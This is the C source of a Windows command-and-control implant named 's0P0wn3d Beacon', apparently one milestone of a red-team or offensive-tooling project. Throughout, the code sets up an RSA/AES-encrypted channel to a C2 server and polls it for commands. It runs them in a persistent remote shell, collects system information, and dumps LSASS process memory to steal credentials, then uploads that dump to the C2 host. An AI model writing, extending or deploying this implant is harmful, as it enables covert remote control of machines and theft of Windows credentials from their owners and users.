/*
 * agent/main.c — s0P0wn3d Beacon (M3)
 *
 * Windows agent with:
 *   - RSA-2048 key exchange (one-time handshake)
 *   - AES-256-CBC encrypted communication
 *   - Persistent shell session
 *   - LSASS memory dump (credential extraction)
 *
 * ATT&CK: T1059.003, T1071.001, T1573, T1003.001
 */

#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <winsock2.h>
#include <objbase.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "../shared/protocol.h"
#include "../shared/http.h"
#include "../shared/crypto.h"
#include "../shared/cJSON.h"
#include "shell.h"
#include "memdump.h"

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "ole32.lib")

/* ── Session state ─────────────────────────────────────────────────── */

typedef struct {
    char     session_id[MAX_SESSION_ID];
    unsigned char session_key[AES_KEY_SIZE];
    int      handshake_done;
    int      seq;
} agent_state_t;

static agent_state_t g_state;

/* ── Session ID generation ─────────────────────────────────────────── */

static void generate_session_id(char *out, size_t out_size)
{
    GUID guid;
    CoCreateGuid(&guid, NULL);
    snprintf(out, out_size,
             "%08lX-%04X-%04X-%02X%02X-%02X%02X%02X%02X%02X%02X",
             (unsigned long)guid.Data1,
             guid.Data2, guid.Data3,
             guid.Data4[0], guid.Data4[1],
             guid.Data4[2], guid.Data4[3],
             guid.Data4[4], guid.Data4[5],
             guid.Data4[6], guid.Data4[7]);
}

/* ── System info ───────────────────────────────────────────────────── */

static void get_system_info(char *out, size_t out_size)
{
    char username[256] = "";
    DWORD username_len = sizeof(username);
    GetUserNameA(username, &username_len);

    char os_ver[256] = "";
    OSVERSIONINFOA osvi;
    osvi.dwOSVersionInfoSize = sizeof(osvi);
    GetVersionExA(&osvi);
    snprintf(os_ver, sizeof(os_ver), "Windows %u.%u (build %u)",
             osvi.dwMajorVersion, osvi.dwMinorVersion, osvi.dwBuildNumber);

    snprintf(out, out_size,
             "user: %s\nos: %s\npid: %lu\n",
             username, os_ver, GetCurrentProcessId());
}

/* ── Crypto helpers ────────────────────────────────────────────────── */

static int encrypt_for_send(const unsigned char *plaintext, size_t plaintext_len,
                            char *out_b64, size_t out_b64_size)
{
    unsigned char encrypted[MAX_ENCRYPTED_LEN];
    size_t enc_len = 0;

    if (crypto_aes_encrypt(g_state.session_key,
                           plaintext, plaintext_len,
                           encrypted, &enc_len) != 0)
        return -1;

    return crypto_base64_encode(encrypted, enc_len, out_b64, out_b64_size);
}

static int decrypt_received(const char *b64_input,
                            char *out_plaintext, size_t out_plaintext_size)
{
    unsigned char decoded[MAX_ENCRYPTED_LEN];
    size_t dec_len = 0;

    if (crypto_base64_decode(b64_input, strlen(b64_input),
                             decoded, &dec_len) != 0)
        return -1;

    unsigned char plaintext[MAX_DECRYPTED_LEN];
    size_t plain_len = 0;

    if (crypto_aes_decrypt(g_state.session_key,
                           decoded, dec_len,
                           plaintext, &plain_len) != 0)
        return -1;

    if (plain_len >= out_plaintext_size)
        plain_len = out_plaintext_size - 1;

    memcpy(out_plaintext, plaintext, plain_len);
    out_plaintext[plain_len] = '\0';
    return 0;
}

/* ── Handshake ─────────────────────────────────────────────────────── */

static int perform_handshake(void)
{
    char resp_buf[4096];
    char pub_pem[2048];
    unsigned char rsa_ciphertext[256];
    size_t rsa_ciphertext_len = 0;
    char b64_ciphertext[512];
    char post_resp[256];

    printf("[agent] performing handshake...\n");

    long len = http_get(C2_HOST, C2_PORT, EP_KEY, resp_buf, sizeof(resp_buf));
    if (len <= 0) {
        fprintf(stderr, "[agent] handshake: failed to GET /key\n");
        return -1;
    }

    if (crypto_base64_decode(resp_buf, strlen(resp_buf),
                             (unsigned char *)pub_pem,
                             (size_t *)&len) != 0) {
        fprintf(stderr, "[agent] handshake: failed to decode public key\n");
        return -1;
    }
    pub_pem[len] = '\0';

    if (crypto_random(g_state.session_key, AES_KEY_SIZE) != 0) {
        fprintf(stderr, "[agent] handshake: failed to generate session key\n");
        return -1;
    }

    if (crypto_rsa_encrypt(pub_pem,
                           g_state.session_key, AES_KEY_SIZE,
                           rsa_ciphertext, &rsa_ciphertext_len) != 0) {
        fprintf(stderr, "[agent] handshake: RSA encrypt failed\n");
        return -1;
    }

    if (crypto_base64_encode(rsa_ciphertext, rsa_ciphertext_len,
                             b64_ciphertext, sizeof(b64_ciphertext)) != 0) {
        fprintf(stderr, "[agent] handshake: base64 encode failed\n");
        return -1;
    }

    len = http_post(C2_HOST, C2_PORT, EP_HANDSHAKE,
                    b64_ciphertext, post_resp, sizeof(post_resp));
    if (len <= 0) {
        fprintf(stderr, "[agent] handshake: failed to POST /handshake\n");
        return -1;
    }

    g_state.handshake_done = 1;
    printf("[agent] handshake complete — AES-256-CBC session established\n");
    return 0;
}

/* ── Creds command handler ─────────────────────────────────────────── */

/*
 * Execute the "creds" command:
 *   1. Dump LSASS memory
 *   2. POST the raw binary to /dump (encrypted)
 *   3. Return a summary string
 */
static void handle_creds(char *output, size_t output_size)
{
    /* Allocate dump buffer (10 MB) */
    unsigned char *dump_buf = (unsigned char *)malloc(DUMP_MAX_SIZE);
    if (!dump_buf) {
        strncpy(output, "creds: malloc failed", output_size - 1);
        return;
    }

    size_t dump_size = 0;

    /* Dump LSASS */
    if (memdump_process("lsass.exe", dump_buf, &dump_size, DUMP_MAX_SIZE) != 0) {
        free(dump_buf);
        strncpy(output, "creds: lsass dump failed (access denied or not found)",
                output_size - 1);
        return;
    }

    if (dump_size == 0) {
        free(dump_buf);
        strncpy(output, "creds: lsass dump empty", output_size - 1);
        return;
    }

    /* Encrypt: AES adds IV(16) + padding(up to 16) */
    size_t enc_buf_size = dump_size + AES_IV_SIZE + 16;
    unsigned char *enc_buf = (unsigned char *)malloc(enc_buf_size);
    if (!enc_buf) {
        free(dump_buf);
        strncpy(output, "creds: malloc (encrypt) failed", output_size - 1);
        return;
    }

    size_t enc_len = 0;
    if (crypto_aes_encrypt(g_state.session_key, dump_buf, dump_size,
                           enc_buf, &enc_len) != 0) {
        free(enc_buf);
        free(dump_buf);
        strncpy(output, "creds: encrypt failed", output_size - 1);
        return;
    }
    free(dump_buf);

    /* Base64 encode: ~4/3 of enc_len */
    size_t b64_size = (enc_len * 4 / 3) + 64;
    char *b64_buf = (char *)malloc(b64_size);
    if (!b64_buf) {
        free(enc_buf);
        strncpy(output, "creds: malloc (base64) failed", output_size - 1);
        return;
    }

    if (crypto_base64_encode(enc_buf, enc_len, b64_buf, b64_size) != 0) {
        free(b64_buf);
        free(enc_buf);
        strncpy(output, "creds: base64 encode failed", output_size - 1);
        return;
    }
    free(enc_buf);

    char post_resp[256];
    long resp_len = http_post(C2_HOST, C2_PORT, EP_DUMP,
                              b64_buf, post_resp, sizeof(post_resp));

    free(b64_buf);

    if (resp_len > 0) {
        snprintf(output, output_size,
                 "creds: lsass dump sent (%zu bytes, encrypted)\n",
                 dump_size);
    } else {
        snprintf(output, output_size,
                 "creds: lsass dump generated (%zu bytes) but POST /dump failed\n",
                 dump_size);
    }
}

/* ── Command dispatcher ────────────────────────────────────────────── */

typedef struct {
    const char *cmd;
    const char *args;
    int         seq;
} command_t;

static void dispatch_command(const command_t *cmd,
                             shell_session_t *shell,
                             char *output, size_t output_size)
{
    output[0] = '\0';

    if (strcmp(cmd->cmd, CMD_SHELL) == 0) {
        if (!shell->active) {
            if (shell_start(shell) != 0) {
                strncpy(output, "shell_start_error", output_size - 1);
                return;
            }
        }
        if (cmd->args && cmd->args[0] != '\0') {
            if (shell_exec(shell, cmd->args, output, output_size) != 0) {
                strncpy(output, "shell_exec_error", output_size - 1);
                shell_stop(shell);
            }
        } else {
            snprintf(output, output_size, "shell_active (pid: %lu)\n",
                     GetProcessId(shell->hProcess));
        }

    } else if (strcmp(cmd->cmd, CMD_SHELL_STOP) == 0) {
        if (shell->active) {
            shell_stop(shell);
            snprintf(output, output_size, "shell_stopped\n");
        } else {
            snprintf(output, output_size, "shell_not_active\n");
        }

    } else if (strcmp(cmd->cmd, CMD_INFO) == 0) {
        get_system_info(output, output_size);

    } else if (strcmp(cmd->cmd, CMD_CREDS) == 0) {
        handle_creds(output, output_size);

    } else {
        snprintf(output, output_size, "unknown_cmd: %s\n", cmd->cmd);
    }
}

/* ── Beacon loop ───────────────────────────────────────────────────── */

static void beacon_loop(void)
{
    shell_session_t shell;
    memset(&shell, 0, sizeof(shell));

    char resp_buf[MAX_OUTPUT_LEN];
    char plaintext_buf[MAX_OUTPUT_LEN];
    char output_buf[MAX_OUTPUT_LEN];
    char post_body[MAX_ENCRYPTED_LEN];
    char post_resp[256];

    int poll_count = 0;

    for (;;) {
        poll_count++;

        if (!g_state.handshake_done) {
            if (perform_handshake() != 0) {
                Sleep(POLL_INTERVAL * 1000);
                continue;
            }
        }

        /* 1. Poll controller */
        long len = http_get(C2_HOST, C2_PORT, EP_PING, resp_buf, sizeof(resp_buf));
        if (len <= 0) {
            fprintf(stderr, "[agent] poll #%d: no response\n", poll_count);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        /* 2. Decrypt response */
        if (decrypt_received(resp_buf, plaintext_buf, sizeof(plaintext_buf)) != 0) {
            fprintf(stderr, "[agent] poll #%d: decrypt failed\n", poll_count);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        /* 3. Parse JSON */
        cJSON *root = cJSON_Parse(plaintext_buf);
        if (!root) {
            fprintf(stderr, "[agent] poll #%d: invalid JSON\n", poll_count);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        command_t cmd;
        cmd.cmd  = CMD_NONE;
        cmd.args = "";
        cmd.seq  = 0;

        cJSON *cmd_json  = cJSON_GetObjectItem(root, "cmd");
        cJSON *args_json = cJSON_GetObjectItem(root, "args");
        cJSON *seq_json  = cJSON_GetObjectItem(root, "seq");

        if (cJSON_IsString(cmd_json) && cmd_json->valuestring[0] != '\0')
            cmd.cmd = cmd_json->valuestring;
        if (cJSON_IsString(args_json))
            cmd.args = args_json->valuestring;
        if (cJSON_IsNumber(seq_json))
            cmd.seq = (int)seq_json->valuedouble;

        /* 4. Heartbeat */
        if (cmd.cmd == CMD_NONE || strcmp(cmd.cmd, CMD_NONE) == 0) {
            cJSON_Delete(root);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        printf("[agent] poll #%d: cmd='%s' args='%s' seq=%d\n",
               poll_count, cmd.cmd, cmd.args, cmd.seq);

        /* 5. Dispatch */
        dispatch_command(&cmd, &shell, output_buf, sizeof(output_buf));

        /* 6. Build result JSON */
        cJSON *result = cJSON_CreateObject();
        cJSON_AddStringToObject(result, "output", output_buf);
        cJSON_AddStringToObject(result, "session", g_state.session_id);
        cJSON_AddNumberToObject(result, "seq", cmd.seq);
        cJSON_AddStringToObject(result, "status", "ok");

        char *result_str = cJSON_PrintUnformatted(result);

        /* 7. Encrypt and POST */
        if (encrypt_for_send((const unsigned char *)result_str, strlen(result_str),
                             post_body, sizeof(post_body)) != 0) {
            fprintf(stderr, "[agent] poll #%d: encrypt failed\n", poll_count);
            free(result_str);
            cJSON_Delete(result);
            cJSON_Delete(root);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        http_post(C2_HOST, C2_PORT, EP_RESULT, post_body, post_resp, sizeof(post_resp));
        printf("[agent] poll #%d: result sent (%zu bytes)\n",
               poll_count, strlen(output_buf));

        free(result_str);
        cJSON_Delete(result);
        cJSON_Delete(root);

        /* 8. Sleep */
        Sleep(POLL_INTERVAL * 1000);
    }

    shell_stop(&shell);
}

/* ── Entry point ───────────────────────────────────────────────────── */

int main(void)
{
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        fprintf(stderr, "[agent] WSAStartup failed\n");
        return 1;
    }

    CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);

    memset(&g_state, 0, sizeof(g_state));
    generate_session_id(g_state.session_id, sizeof(g_state.session_id));
    g_state.handshake_done = 0;
    g_state.seq = 0;

    printf("[agent] ═══════════════════════════════════════════\n");
    printf("[agent]  s0P0wn3d Beacon — M3 (Credential Access)\n");
    printf("[agent] ═══════════════════════════════════════════\n");
    printf("[agent] session: %s\n", g_state.session_id);
    printf("[agent] target:  %s:%d\n", C2_HOST, C2_PORT);
    printf("[agent] poll:    %ds\n", POLL_INTERVAL);
    printf("[agent] crypto:  RSA-2048-OAEP + AES-256-CBC\n");
    printf("[agent] creds:   LSASS memory dump (Win32 API)\n");
    printf("[agent] ═══════════════════════════════════════════\n");

    beacon_loop();

    CoUninitialize();
    WSACleanup();
    return 0;
}